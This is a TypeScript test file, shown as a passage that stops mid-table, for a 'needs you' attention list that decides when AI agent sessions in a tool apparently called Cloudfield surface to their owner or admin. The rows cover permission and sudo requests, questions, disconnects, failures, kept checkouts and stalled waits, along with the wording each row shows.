import { bareOrigin, edgeNotice, needsYou, needsYouConditions, waitingOn, type AttentionState, type NeedsYouID } from '@/lib/needs-you'
import { groupOf, presentRun } from '@/lib/status'
import type { Run, ServerEdge } from '@/lib/types'
import { createRootStore } from '@/store'
import { toRecord, type RunRecord } from '@/store/runs'
import {
  alice,
  bob,
  roomMessage,
  run,
  stateContext,
  workspace,
} from '@/test/fixtures'

const record = (over: Parameters<typeof run>[0] = {}): RunRecord => toRecord(run(over))
const keptRefusal = { branch: 'cloudfield/run_1', outcome: 'checkout-kept', head: '', size: 0, whole: true, bound: 0, error: 'a stash holds work', note: '', retry: false, kept: true } as const

describe('a checkout the server keeps', () => {
  const ended = (over: Partial<Run> = {}) =>
    record({ status: 'interrupted', state: '', finish_unopened: true, status_changed_at: '2026-08-14T10:10:00Z', publish_refusals: [keptRefusal], ...over })

  it('stands in for the ended row, since the session ended, offering the session', () => {
    const kept = ended()
    const hit = needsYou(kept, stateContext())
    expect(hit?.id).toBe('checkout-kept')
    expect(hit?.since(kept, stateContext())).toBe('2026-08-14T10:10:00Z')
    expect(hit?.action(kept)).toEqual({ kind: 'open', label: 'Open' })
    expect(groupOf(presentRun(kept, stateContext()))).toBe('needs-you')
    expect(needsYou(ended({ status: 'completed', review: 'ready' }), stateContext())?.id).toBe('checkout-kept')
  })

  it.each([
    ['its checkout is no longer kept', { publish_refusals: [{ ...keptRefusal, kept: false }] }],
    ['only a branch is unpublished', { publish_refusals: [{ ...keptRefusal, outcome: 'publish-failed' }] }],
    ['it is archived', { archived_at: '2026-08-14T10:15:00Z', finish_unopened: false }],
    ["it is someone else's", { member_id: bob.id }],
    ['it is open again', { status: 'running', state: 'working' }],
  ] satisfies [string, Partial<Run>][])('is not listed when %s', (_, over) => {
    expect(needsYou(ended(over), stateContext())?.id).not.toBe('checkout-kept')
  })

  const subsession = (over: Partial<Run> = {}) => ended({ id: 'run_child', parent_run_id: 'run_parent', ...over })

  it('lists an ended parent the server names for its subsessions, in its words, though it keeps none itself', () => {
    const parent = record({ id: 'run_parent', status: 'completed', state: '', review: 'ready' })
    const words = 'Checkouts kept for 3 subsessions'
    const ctx = stateContext({ keptItems: { run_parent: words } })
    expect(presentRun(parent, ctx)).toMatchObject({ reason: words, needsYou: { id: 'checkout-kept' } })
    expect(needsYou({ ...parent, status: 'running' }, ctx)?.id).not.toBe('checkout-kept')
  })

  it('lists an attached subsession only where a server item names it, and a detached one as any session', () => {
    expect(needsYou(subsession(), stateContext({ runs: { run_parent: record({ id: 'run_parent', status: 'completed' }) }, endedItems: {}, keptItems: { run_parent: 'Checkouts kept for 1 subsession' } }))).toBeUndefined()
    expect(needsYou(subsession(), stateContext({ keptItems: { run_child: 'Checkouts kept for 1 subsession' } }))?.id).toBe('checkout-kept')
    expect(needsYou(subsession({ detached: true }), stateContext({ keptItems: {} }))?.id).toBe('checkout-kept')
  })

  it('lists an attached subsession before the list is read only once the store holds its parent as ended', () => {
    const parent = (status: Run['status']) => ({ run_parent: record({ id: 'run_parent', status }) })
    expect(needsYou(subsession(), stateContext({ runs: parent('running') }))).toBeUndefined()
    expect(needsYou(subsession(), stateContext())).toBeUndefined()
    expect(needsYou(subsession(), stateContext({ runs: parent('completed') }))?.id).toBe('checkout-kept')
  })
})

describe("an open session's diff a refusal stopped", () => {
  const refused = (over: Partial<Run> = {}) =>
    record({ checkout_refused: { since: '2026-08-14T10:05:00Z', error: 'the 2048-byte pack\'s check passed its 2h0m0s maximum' }, ...over })

  it('is listed for its owner since the refusal began, opening its changes', () => {
    const stopped = refused()
    const hit = needsYou(stopped, stateContext())
    expect(hit?.id).toBe('checkout-refused')
    expect(hit?.since(stopped, stateContext())).toBe('2026-08-14T10:05:00Z')
    expect(hit?.target(stopped)).toBe('changes')
    expect(groupOf(presentRun(stopped, stateContext()))).toBe('needs-you')
  })

  it.each([
    ['no refusal stopped it', { checkout_refused: undefined }],
    ["it is someone else's", { member_id: bob.id }],
    ['it ended', { status: 'interrupted', state: '' }],
    ['its agent reported a success that awaits review', { status: 'needs-attention', state: 'finished', review: 'ready' }],
  ] satisfies [string, Partial<Run>][])('is not listed when %s', (_, over) => {
    expect(needsYou(refused(over), stateContext())?.id).not.toBe('checkout-refused')
  })

  it('comes after a failure its owner has not seen', () => {
    expect(needsYou(refused({ status: 'needs-attention', state: 'failed', outcome_unseen: true }), stateContext())?.id).toBe('failed')
  })

  it.each([
    ['a failure its owner saw', { status: 'needs-attention', state: 'failed', outcome_unseen: false }],
    ['a success its owner reviewed', { status: 'needs-attention', state: 'finished', review: 'accepted' }],
    ['a success that waits for its open subsession', { status: 'needs-attention', state: 'finished', review: 'ready', open_subsessions: 1 }],
  ] satisfies [string, Partial<Run>][])('is listed beside %s', (_, over) => {
    expect(needsYou(refused(over), stateContext())?.id).toBe('checkout-refused')
  })
})

it.each(['tui', 'acp'] as const)('keeps actual requests ahead of a reported %s outcome', (mode) => {
  const parked = record({
    mode, acp: mode === 'acp', status: 'needs-attention', state: 'failed',
    reason: 'agent reported failure', outcome_unseen: true,
  })
  expect(needsYou(parked, stateContext())?.id).toBe('failed')
  expect(needsYou({
    ...parked, pending_inputs: [{ id: 'permission_1', session_id: 'session_1', kind: 'permission' }],
  }, stateContext())?.id).toBe('permission')
  expect(needsYou({
    ...parked, pending_inputs: [{ id: 'question_1', session_id: 'session_1', kind: 'question' }],
  }, stateContext())?.id).toBe('question')
  const success = { ...parked, state: 'finished' as const, reason: 'agent reported success' }
  expect(needsYou(success, stateContext())).toBeUndefined()
  expect(presentRun(success, stateContext())).toMatchObject({ state: 'ready', reason: 'Agent reported success' })
  const ready = { ...success, review: 'ready' as const }
  expect(needsYou(ready, stateContext())).toBeUndefined()
  for (const finished of [ready, { ...ready, status: 'completed' as const, state: undefined }, { ...ready, parent_run_id: 'run_0', detached: true }, { ...ready, review: 'later' as const }]) {
    const shown = presentRun(finished, stateContext())
    expect(shown).toMatchObject({ state: 'ready' })
    expect(shown.needsYou).toBeUndefined()
    expect(groupOf(shown)).toBe('review')
  }
  const subsession = presentRun({ ...ready, parent_run_id: 'run_0' }, stateContext())
  expect(subsession).toMatchObject({ state: 'reported' })
  expect(groupOf(subsession)).toBe('finished')
  expect(needsYou({ ...ready, pending_inputs: [{ id: 'question_1', session_id: 'session_1', kind: 'question' }] }, stateContext())?.id).toBe('question')
})

it("asks an admin to answer a sudo request only where they administer the run's workspace", () => {
  const sudo = record({ member_id: bob.id, pending_inputs: [{ id: 'sudo-1', session_id: 'aether-sudo', kind: 'permission', title: 'Run as root in /workspace: id' }] })
  const viewing = (role: 'admin' | 'collaborator') => stateContext({
    viewerID: alice.id, viewerRole: 'admin', workspaces: { [workspace.id]: { ...workspace, role } },
  })
  expect(needsYou(sudo, viewing('admin'))?.id).toBe('sudo')
  expect(needsYou(sudo, viewing('collaborator'))).toBeUndefined()
})

const rows: {
  id: NeedsYouID
  run: RunRecord
  ctx: Parameters<typeof stateContext>[0]
  reason: string
  state?: AttentionState
}[] = [
  {
    id: 'sudo',
    run: record({ pending_inputs: [{ id: 'sudo-1', session_id: 'aether-sudo', kind: 'permission', title: 'Run as root in /workspace: apt-get install -y jq' }] }),
    ctx: {},
    reason: 'Permission requested',
  },
  {
    id: 'permission',
    run: record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'permission' }] }),
    ctx: {},
    reason: 'Permission: answer in the terminal',
  },
  {
    id: 'question',
    run: record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'question' }] }),
    ctx: {},
    reason: 'Question: answer in the terminal',
  },
  {
    // The server's question stands in for the needs-input row it replaces.
    id: 'ask',
    run: record({ state: 'needs-you', reason: 'needs input: which database?' }),
    ctx: { askItems: { run_1: { reason: 'Waits on your answer', question: 'q-1' } } },
    reason: 'Waits on your answer',
  },
  {
    id: 'queued-message',
    run: record({ member_id: bob.id }),
    ctx: {
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 1,
          controller: { member_id: alice.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
      roomMessages: {
        run_1: [roomMessage({ actor_id: bob.id, actor_display_name: 'Bob', kind: 'steer_request', state: 'queued' })],
      },
    },
    reason: 'Bob sent a message, approve to deliver',
  },
  {
    id: 'room-question',
    run: record(),
    ctx: { roomMessages: { run_1: [roomMessage({ actor_id: bob.id, kind: 'question', body: 'which port?' })] } },
    reason: 'Bob asked you: which port?',
  },
  {
    id: 'conversation',
    run: record({
      mode: 'acp', acp: true, status: 'needs-attention', state: 'disconnected',
      reason: 'enhanced session failed: open the agent conversation: restore conversation sess-1: Session not found',
      conversation_error: 'open the agent conversation: restore conversation sess-1: Session not found',
    }),
    ctx: {},
    reason: 'Conversation not restored: open the agent conversation: restore conversation sess-1: Session not found',
    state: 'disconnected',
  },
  {
    id: 'disconnected',
    run: record({ status: 'needs-attention', state: 'disconnected', reason: 'enhanced session failed: acphost: initialize: EOF' }),
    ctx: {},
    reason: 'Enhanced could not start: acphost: initialize: EOF',
    state: 'disconnected',
  },
  {
    id: 'blocked',
    run: record({ status: 'needs-attention', state: 'needs-you', reason: 'blocked: no database access' }),
    ctx: {},
    reason: 'Blocked: no database access',
  },
  {
    id: 'needs-input',
    run: record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' }),
    ctx: {},
    reason: 'Agent asks: Which database?',
  },
  {
    id: 'checkout-refused',
    run: record({ checkout_refused: { since: '2026-08-14T10:05:00Z', error: 'the 2048-byte pack\'s check passed its 2h0m0s maximum', reported: 'git fsck: missing blob' } }),
    ctx: {},
    reason: 'Diff not current: the 2048-byte pack\'s check passed its 2h0m0s maximum Reported by the session: git fsck: missing blob',
  },
  {
    id: 'failed',
    run: record({
      mode: 'acp', acp: true, status: 'needs-attention', state: 'failed',
      reason: 'enhanced turn failed: acphost: session/prompt: EOF', outcome_unseen: true,
    }),
    ctx: {},
    reason: 'Turn failed: acphost: session/prompt: EOF',
    state: 'failed',
  },
  {
    id: 'checkout-kept',
    run: record({ status: 'merged', state: '', publish_refusals: [keptRefusal] }),
    ctx: {},
    reason: 'Checkout kept for branch cloudfield/run_1: a stash holds work',
  },
  {
    id: 'ended',
    run: record({ status: 'interrupted', state: '', finish_unopened: true, status_changed_at: '2026-08-14T10:10:00Z' }),
    ctx: {},
    reason: 'Ended by a server restart before it finished · open it to see where it stopped',
    state: 'interrupted',
  },
]

describe('a session the server ended', () => {
  const ended = (over: Partial<Run> = {}) =>
    record({ status: 'interrupted', state: '', finish_unopened: true, status_changed_at: '2026-08-14T10:10:00Z', ...over })

  it('words a failure with its reason', () => {
    const failed = ended({ status: 'failed', reason: 'enhanced turn failed: acphost: session/prompt: EOF' })
    const shown = presentRun(failed, stateContext())
    expect(shown).toMatchObject({ state: 'failed', reason: 'Ended: Turn failed: acphost: session/prompt: EOF before it finished · open it to see where it stopped' })
    const bare = ended({ status: 'failed', reason: '' })
    expect(needsYou(bare, stateContext())?.reason(bare, stateContext())).toBe('Ended: failed before it finished · open it to see where it stopped')
    expect(shown.needsYou?.action(failed)).toEqual({ kind: 'open', label: 'Open' })
    expect(groupOf(shown)).toBe('needs-you')
  })

  it.each([
    ['opened', { finish_unopened: false }],
    ['a failure its agent reported', { status: 'failed', outcome_unseen: true }],
    ['archived', { archived_at: '2026-08-14T10:15:00Z' }],
    ['ended over 7 days ago', { status_changed_at: '2026-08-07T10:19:00Z' }],
    ["someone else's", { member_id: bob.id }],
    ['completed', { status: 'completed' }],
    ['live with a reported success', { status: 'needs-attention', state: 'finished', reason: 'agent reported success', review: 'ready' }],
  ] satisfies [string, Partial<Run>][])('is not listed when %s', (_, over) => {
    expect(needsYou(ended(over), stateContext())).toBeUndefined()
  })

  it('reads its 7 days on the server clock, and a server item decides them', () => {
    const old = ended({ status_changed_at: '2026-08-06T11:20:00Z' })
    expect(needsYou(old, stateContext())).toBeUndefined()
    expect(needsYou(old, stateContext({ serverOffset: -2 * 24 * 60 * 60 * 1000 }))?.id).toBe('ended')
    expect(needsYou(old, stateContext({ endedItems: { run_1: 'Ended by a server restart before it finished · open it to see where it stopped' } }))?.id).toBe('ended')
  })

  it('lists a subsession the server names, whose parent the store does not hold, in its words', () => {
    const child = ended({ id: 'run_child', parent_run_id: 'run_parent' })
    const words = 'Ended by a server restart with unmerged work on cloudfield/run-child · open it to continue from the branch'
    const context = stateContext({ endedItems: { run_child: words } })
    expect(needsYou(child, context)?.reason(child, context)).toBe(words)
    expect(needsYou({ ...child, finish_unopened: false }, context)).toBeUndefined()
  })

  it('lists an attached subsession only once the store holds its parent as ended', () => {
    const child = ended({ id: 'run_child', parent_run_id: 'run_parent' })
    const parent = (status: Run['status']) => ({ run_parent: record({ id: 'run_parent', status }) })
    expect(needsYou(child, stateContext({ runs: parent('running') }))).toBeUndefined()
    expect(needsYou(child, stateContext({ runs: parent('interrupted') }))?.id).toBe('ended')
    expect(needsYou(child, stateContext())).toBeUndefined()
    expect(needsYou({ ...child, detached: true }, stateContext({ runs: parent('running') }))?.id).toBe('ended')
  })
})

describe('needs you conditions', () => {
  it('has one test row per condition', () => {
    expect(rows.map((row) => row.id).sort()).toEqual(needsYouConditions.map((c) => c.id).sort())
  })

  it.each(rows)('$id needs the member who can resolve it', ({ id, run: r, ctx, reason, state = 'needs-you' }) => {
    const context = stateContext(ctx)
    const hit = needsYou(r, context)
    expect(hit?.id).toBe(id)
    expect(hit?.reason(r, context)).toBe(reason)
    expect(presentRun(r, context)).toMatchObject({ state, reason })
  })

  it("words a Standard session's conversation row as its agent not running, for its owner while it is not paused", () => {
    const exited = 'the agent exited with code 0'
    const shell = record({ status: 'needs-attention', state: 'waiting', reason: `agent not running: ${exited}`, conversation_error: exited, conversation_resumable: true })
    const owner = stateContext()
    const hit = needsYou(shell, owner)
    expect(hit?.id).toBe('conversation')
    expect(hit?.reason(shell, owner)).toBe(`Agent not running: ${exited}`)
    expect(hit?.state(shell)).toBe('not-running')
    expect(hit?.target(shell)).toBe('run')
    expect(hit?.action(shell).label).toBe('Open')
    expect(needsYou(shell, stateContext({ viewerID: bob.id, viewerRole: bob.role }))).toBeUndefined()
    expect(needsYou({ ...shell, paused: true }, owner)).toBeUndefined()
  })

  it('marks a queued message or a question an assistant sent', () => {
    for (const id of ['queued-message', 'room-question'] as const) {
      const row = rows.find((r) => r.id === id)!
      const messages = row.ctx!.roomMessages!.run_1.map((m) => ({ ...m, via: 'the Assistant' }))
      const context = stateContext({ ...row.ctx, roomMessages: { run_1: messages } })
      expect(needsYou(row.run, context)?.reason(row.run, context)).toBe(row.reason.replace('Bob', 'Bob\'s Assistant'))
      const connector = stateContext({ ...row.ctx, roomMessages: { run_1: messages.map((m) => ({ ...m, via: 'The Assistant' })) } })
      expect(needsYou(row.run, connector)?.reason(row.run, connector)).toBe(row.reason.replace('Bob', 'Bob (The Assistant connector)'))
    }
  })

  it('asks nobody to approve a message that waits for the sandbox, the agent or a conversation', () => {
    const controlled = record({ member_id: bob.id, controller_member_id: alice.id })
    for (const cause of ['sandbox', 'agent_not_running', 'conversation_not_open'] as const) {
      const held = roomMessage({ actor_id: bob.id, kind: 'steer_request', state: 'sent', agent_delivery: 'queued', cause })
      expect(needsYou(controlled, stateContext({ roomMessages: { run_1: [held] } }))).toBeUndefined()
    }
  })

  it('asks the member in control of their own session about a held mail wake', () => {
    const wake = roomMessage({ kind: 'steer_request', state: 'queued', via: 'agent mail' })
    const context = stateContext({ roomMessages: { run_1: [wake, roomMessage({ id: 'own', kind: 'steer_request', state: 'queued' })] } })
    const controlled = record({ controller_member_id: alice.id })
    expect(needsYou(controlled, context)?.reason(controlled, context)).toBe('The agent has unread mail. Cloudfield will type a line telling it to read its inbox.')
    expect(needsYou(controlled, stateContext({ roomMessages: { run_1: [{ ...wake, via: undefined }] } }))).toBeUndefined()
  })

  it('needs nobody for a plain working run', () => {
    expect(needsYou(record(), stateContext())).toBeUndefined()
    expect(presentRun(record({ status: 'queued' }), stateContext()).state).toBe('working')
  })

  it("needs the owner for a standalone run's blocked report", () => {
    const blocked = record({ status: 'needs-attention', state: 'needs-you', reason: 'blocked: need database credentials' })
    expect(presentRun(blocked, stateContext())).toMatchObject({
      state: 'needs-you',
      reason: 'Blocked: need database credentials',
    })
  })

  // The same cases as the attention table in docs/failure-handling.md.
  it.each([
    ['a request', { state: 'needs-you' }, 'needs-input'],
    ['a disconnected agent', { state: 'disconnected' }, 'disconnected'],
    ['an unseen failure', { state: 'failed', outcome_unseen: true }, 'failed'],
    ['a seen failure', { state: 'failed' }, undefined],
    ['an unseen success', { state: 'finished', outcome_unseen: true }, undefined],
    ['a working session', { status: 'running', state: 'working' }, undefined],
    ['an idle session', { state: 'idle' }, undefined],
    ['a session waiting on its agents', { state: 'waiting-agents' }, undefined],
    ['a session waiting on a tool', { state: 'waiting-tools' }, undefined],
    ['a paused request', { state: 'needs-you', paused: true }, undefined],
    ['a paused disconnect', { state: 'disconnected', paused: true }, undefined],
    ['a usage limit Cloudfield resumes', { state: 'idle', reason: "Usage limit reached on Alice's account; moving to Bob's account" }, undefined],
    ['an interrupted Enhanced turn', { mode: 'acp', acp: true, state: 'needs-you', reason: 'turn interrupted' }, 'needs-input'],
    ['an Enhanced turn stopped short', { mode: 'acp', acp: true, state: 'needs-you', reason: 'turn ended: max_tokens' }, 'needs-input'],
    ['a cancelled Enhanced turn', { mode: 'acp', acp: true, state: 'idle', reason: 'turn cancelled' }, undefined],
    ['a usage limit Cloudfield cannot resume', { state: 'needs-you', reason: "Usage limit reached on Alice's account; no fallback has usage left" }, 'needs-input'],
    ['a Background request', { mode: 'headless', state: 'needs-you' }, 'needs-input'],
    ['a Background failure', { mode: 'headless', state: 'failed', outcome_unseen: true }, 'failed'],
    ["a subsession's request", { parent_run_id: 'run_parent', state: 'needs-you', reason: 'needs input: Which port?' }, 'needs-input'],
    ['a blocked report', { state: 'needs-you', reason: 'blocked: no database access' }, 'blocked'],
    ['a finished session with its outcome unseen', { status: 'failed', state: '', outcome_unseen: true }, undefined],
    ['a live session with no state', { state: '' }, undefined],
  ] satisfies [string, Partial<Run>, NeedsYouID | undefined][])('attention for %s: %s', (_, fields, want) => {
    expect(needsYou(record({ status: 'needs-attention', ...fields }), stateContext())?.id).toBe(want)
  })

  it.each([
    ['idle', 'agent idle', 'ended', 'Turn ended without a report'],
    ['waiting', 'turn ended without a report', 'ended', 'Turn ended without a report'],
    ['waiting', 'no update for 12m', 'ended', 'No update for 12m'],
    ['waiting', 'no update for 30m: two reviewers on the parser', 'ended', 'No update for 30m: two reviewers on the parser'],
    ['waiting-ci', 'no update for 30m: CI on PR 12', 'waiting-ci', 'No update for 30m: CI on PR 12'],
    ['waiting-agents', 'waiting for 2 child runs', 'waiting-agents', 'Waiting for 2 subsessions'],
    ['waiting-agents', 'waiting for 1 child run', 'waiting-agents', 'Waiting for 1 subsession'],
    ['idle', 'stalled: no output or file changes for 10m0s', 'ended', 'No output or file changes for 10m0s'],
    ['idle', 'turn cancelled', 'ended', 'Turn cancelled'],
    ['waiting-agents', 'waiting on 3 child runs', 'waiting-agents', 'waiting on 3 child runs'],
    ['waiting-agents', 'working in background: 2 tasks', 'waiting-agents', 'Working in background: 2 tasks'],
    ['waiting-ci', 'waiting for the PR checks', 'waiting-ci', 'waiting for the PR checks'],
    ['waiting-tools', '', 'waiting-tools', 'Waiting for a background process'],
    ['answered', 'explained the retry policy', 'answered', 'explained the retry policy'],
  ] as const)('never needs anyone for a %s session parked with %j', (state, reason, shownState, shown) => {
    for (const acp of [false, true]) {
      const parked = record({ mode: acp ? 'acp' : 'tui', acp, status: 'needs-attention', state, reason: reason || undefined })
      expect(needsYou(parked, stateContext())).toBeUndefined()
      expect(waitingOn(parked, stateContext())).toBeUndefined()
      expect(presentRun(parked, stateContext())).toMatchObject({ state: shownState, reason: shown })
    }
  })

  it.each([
    ['turn interrupted', 'Turn interrupted · reply to continue'],
    ['turn ended: max_tokens', 'Stopped: the reply reached its token limit · reply to continue'],
    [
      'wait broken: pr:o/r#12:checks resolved, but the agent was not woken',
      'Wait broken: pr:o/r#12:checks resolved, but the agent was not woken · reply to continue',
    ],
  ])('asks for a reply to continue an Enhanced session parked with %j', (reason, shown) => {
    const parked = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason })
    const presented = presentRun(parked, stateContext())
    expect(presented).toMatchObject({ state: 'needs-you', reason: shown })
    expect(presented.needsYou?.action(parked)).toEqual({ kind: 'reply', label: 'Reply' })
  })

  it.each([
    ['condition', 'pr:o/r#12:checks: open, 3 checks running'],
    ['source_unknown', 'pr:o/r#12:checks: status unknown'],
    ['system_fault', 'pr:o/r#12:checks: error, waking the agent'],
    ['system_fault', 'cannot read pr:o/r#12:checks for over 1h, so the agent will not be woken'],
    ['unverified', undefined],
  ] as const)('leaves a %s wait out of Needs you until the server parks it there (%j)', (kind, detail) => {
    for (const state of ['waiting-agents', 'waiting-ci', 'waiting-tools'] as const) {
      const parked = record({ status: 'needs-attention', state, reason: 'CI on #12', wait: { kind, detail, error: 'gh: HTTP 502' } })
      expect(needsYou(parked, stateContext())).toBeUndefined()
      expect(presentRun(parked, stateContext()).state).toBe(state)
    }
    const broken = record({
      status: 'needs-attention', state: 'needs-you', cause: 'wait-fault',
      reason: 'wait broken: pr:o/r#12:checks resolved, but the agent was not woken',
      wait: { kind: 'system_fault', detail: 'pr:o/r#12:checks resolved, but the agent was not woken', error: 'deliver wake: session closed' },
    })
    expect(needsYou(broken, stateContext())?.id).toBe('needs-input')
  })

  it.each([
    "account share revoked: Alice revoked access to their account; the session is on Bob's account and its conversation could not be restored: resume failed",
    'login share revoked: Alice turned use for shares off for login work; no other account can run claude',
  ])('shows why a session on a revoked account or login stopped: %s', (reason) => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason })
    expect(needsYou(parked, stateContext())?.id).toBe('needs-input')
    expect(presentRun(parked, stateContext()).reason).not.toBe('Open the session to see its request')
  })

  it("labels a disconnected agent with the server's reason", () => {
    const parked = record({ status: 'needs-attention', state: 'disconnected', reason: "enhanced session ended: the agent's ACP server exited with code 1" })
    expect(presentRun(parked, stateContext())).toMatchObject({ state: 'disconnected', reason: "Agent disconnected: the agent's ACP server exited with code 1" })
    expect(presentRun({ ...parked, reason: 'agent exited 1' }, stateContext()).reason).toBe('Agent exited with code 1')
  })

  it('sends a disconnected Enhanced session to Chat, which has Retry Enhanced, and a Standard one to its terminal', () => {
    const enhanced = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'disconnected', reason: "enhanced session ended: the agent's ACP server exited with code 137" })
    const condition = needsYou(enhanced, stateContext())!
    expect(condition.id).toBe('disconnected')
    expect(condition.action(enhanced)).toEqual({ kind: 'open', label: 'Open chat' })
    expect(condition.target(enhanced)).toBe('chat')
    const standard = record({ status: 'needs-attention', state: 'disconnected', reason: 'agent exited 1' })
    expect(condition.action(standard)).toEqual({ kind: 'open', label: 'Open terminal' })
    expect(condition.target(standard)).toBe('terminal')
  })

  it.each(['agent idle', 'turn cancelled', 'turn interrupted', 'turn ended: refusal', 'needs input: Which database?'])(
    'does not need anyone while an Enhanced session is running after %s',
    (reason) => {
      const running = record({ mode: 'acp', acp: true, status: 'running', state: 'working', reason })
      expect(needsYou(running, stateContext())).toBeUndefined()
      expect(presentRun(running, stateContext()).state).toBe('working')
    },
  )

  it("does not need a member other than the owner for the agent's question", () => {
    const asking = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' })
    const ctx = stateContext({ viewerID: bob.id, viewerRole: bob.role })
    expect(needsYou(asking, ctx)).toBeUndefined()
    expect(presentRun(asking, ctx)).toEqual({ state: 'waiting', reason: 'Waiting for Alice' })
  })

  it('waits on the member in control for a needs-input question in a workspace with questions on', () => {
    const on = { workspaces: { [workspace.id]: { ...workspace, questions: true } } }
    const asking = record({ status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' })
    // Nobody controls it: the owner gets the row and Reply from the run alone, though the list was last
    // read on the question's run.question event, before the session turned needs-you.
    expect(needsYou(asking, stateContext({ ...on, askItems: {} }))?.action(asking)).toEqual({ kind: 'reply', label: 'Reply' })
    expect(presentRun(asking, stateContext({ ...on, viewerID: bob.id, viewerRole: bob.role }))).toEqual({ state: 'waiting', reason: 'Waiting for Alice' })
    // Bob controls it: the question is his, and the owner waits on him.
    const held = { ...asking, controller_member_id: bob.id }
    expect(needsYou(held, stateContext({ ...on, viewerID: bob.id, viewerRole: bob.role }))?.action(held)).toEqual({ kind: 'reply', label: 'Reply' })
    expect(needsYou(held, stateContext(on))).toBeUndefined()
    expect(presentRun(held, stateContext(on))).toEqual({ state: 'waiting', reason: 'Waiting for Bob' })
    // Questions off: the owner's, as before.
    expect(needsYou(held, stateContext())?.id).toBe('needs-input')
  })

  it("shows a paused run as Paused, not the agent's question", () => {
    const asking = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' })
    expect(presentRun(asking, stateContext({ pausedRuns: { [asking.id]: true } }))).toEqual({ state: 'paused', reason: 'Paused' })
  })

  it.each([
    ['permission', 'Permission requested'],
    ['question', 'Question from the agent'],
  ] as const)('gives no terminal instruction for an enhanced session\'s %s', (kind, reason) => {
    const enhanced = record({ mode: 'acp', acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind }] })
    expect(presentRun(enhanced, stateContext())).toMatchObject({ state: 'needs-you', reason })
  })

  describe('a stalled session', () => {
    const parked = (over: Parameters<typeof run>[0]) => record({ status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', ...over })
    const shown = (r: RunRecord) => {
      const presented = presentRun(r, stateContext())
      return [presented.reason, presented.needsYou?.action(r).label]
    }

    it('takes stalled from a run.status event, drops it with the next one, and keeps it over an older read', () => {
      const store = createRootStore()
      store.setState({ runs: { run_1: record({ status: 'needs-attention', state: 'waiting-agents', status_seq: 1 }) } })
      store.getState().applyRunStatus('run_1', { to: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'owed-wake', reason: 'wait broken: a Cloudfield notice arrived at 2026-11-29 03:12 UTC and started no turn', status_seq: 2 }, '2026-11-29T03:22:00Z')
      expect(store.getState().runs.run_1.stalled).toBe('owed-wake')
      store.getState().upsertRun(run({ status: 'needs-attention', state: 'waiting-agents', status_seq: 1 }))
      expect(store.getState().runs.run_1.stalled).toBe('owed-wake')
      store.getState().applyRunStatus('run_1', { to: 'running', state: 'working', cause: 'turn', status_seq: 3 }, '2026-11-29T03:30:00Z')
      expect(store.getState().runs.run_1.stalled).toBeUndefined()
    })

    it('words each rule and offers what answers it', () => {
      const mail = 'wait broken: mail from another session arrived at 2026-11-29 03:12 UTC and started no turn'
      expect(shown(parked({ stalled: 'owed-wake', reason: mail }))).toEqual(['Stalled: mail from another session arrived at 2026-11-29 03:12 UTC and started no turn · reply to continue', 'Reply'])
      expect(shown(parked({ stalled: 'ready-not-queued', reason: 'wait broken: a pull request this session waits on can merge and is not queued: merge or queue it' })))
        .toEqual(['Stalled: a pull request this session waits on can merge and is not queued: merge or queue it', 'Reply'])
      expect(shown(parked({ stalled: 'message-behind-turn', cause: 'stall', reason: 'Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress. Interrupt the turn, or wait for it.' })))
        .toEqual(['Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress. Interrupt the turn, or wait for it.', 'Open'])
      expect(shown(parked({ stalled: 'some-later-rule', reason: 'wait broken: the deploy is held' }))).toEqual(['Stalled: the deploy is held', 'Open'])
      expect(shown(parked({ mode: 'headless', stalled: 'owed-wake', reason: mail }))).toEqual(['Stalled: mail from another session arrived at 2026-11-29 03:12 UTC and started no turn', 'Open'])
    })

    it('reads a broken wait that ends with a rule\'s instruction as that rule, and nothing else', () => {
      expect(shown(parked({ cause: 'stall', reason: 'Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress. Interrupt the turn, or wait for it.' })))
        .toEqual(['Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress. Interrupt the turn, or wait for it.', 'Open'])
      // As an earlier release stored it.
      expect(shown(parked({ cause: 'stall', reason: 'wait broken: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it' })))
        .toEqual(['Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it', 'Open'])
      expect(shown(parked({ cause: 'report', reason: 'needs input: the build hangs. Interrupt the turn, or wait for it.' })))
        .toEqual(['Agent asks: the build hangs. Interrupt the turn, or wait for it.', 'Reply'])
    })

    it('reads a broken wait the server does not call stalled as before', () => {
      expect(shown(parked({ reason: 'wait broken: pr:o/r#12:checks resolved, but the agent was not woken' })))
        .toEqual(['Wait broken: pr:o/r#12:checks resolved, but the agent was not woken · reply to continue', 'Reply'])
    })
  })

  it('treats a Background run the server drives over ACP as Enhanced', () => {
    const background = record({ mode: 'headless', acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'permission' }] })
    const shown = presentRun(background, stateContext())
    expect(shown.reason).toBe('Permission requested')
    expect(shown.needsYou?.action(background)).toEqual({ kind: 'open', label: 'Answer' })
  })

  it.each([
    [{ pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'question' }] }, 'Open terminal'],
    [{ acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'question' }] }, 'Answer'],
    [{ status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' }, 'Reply'],
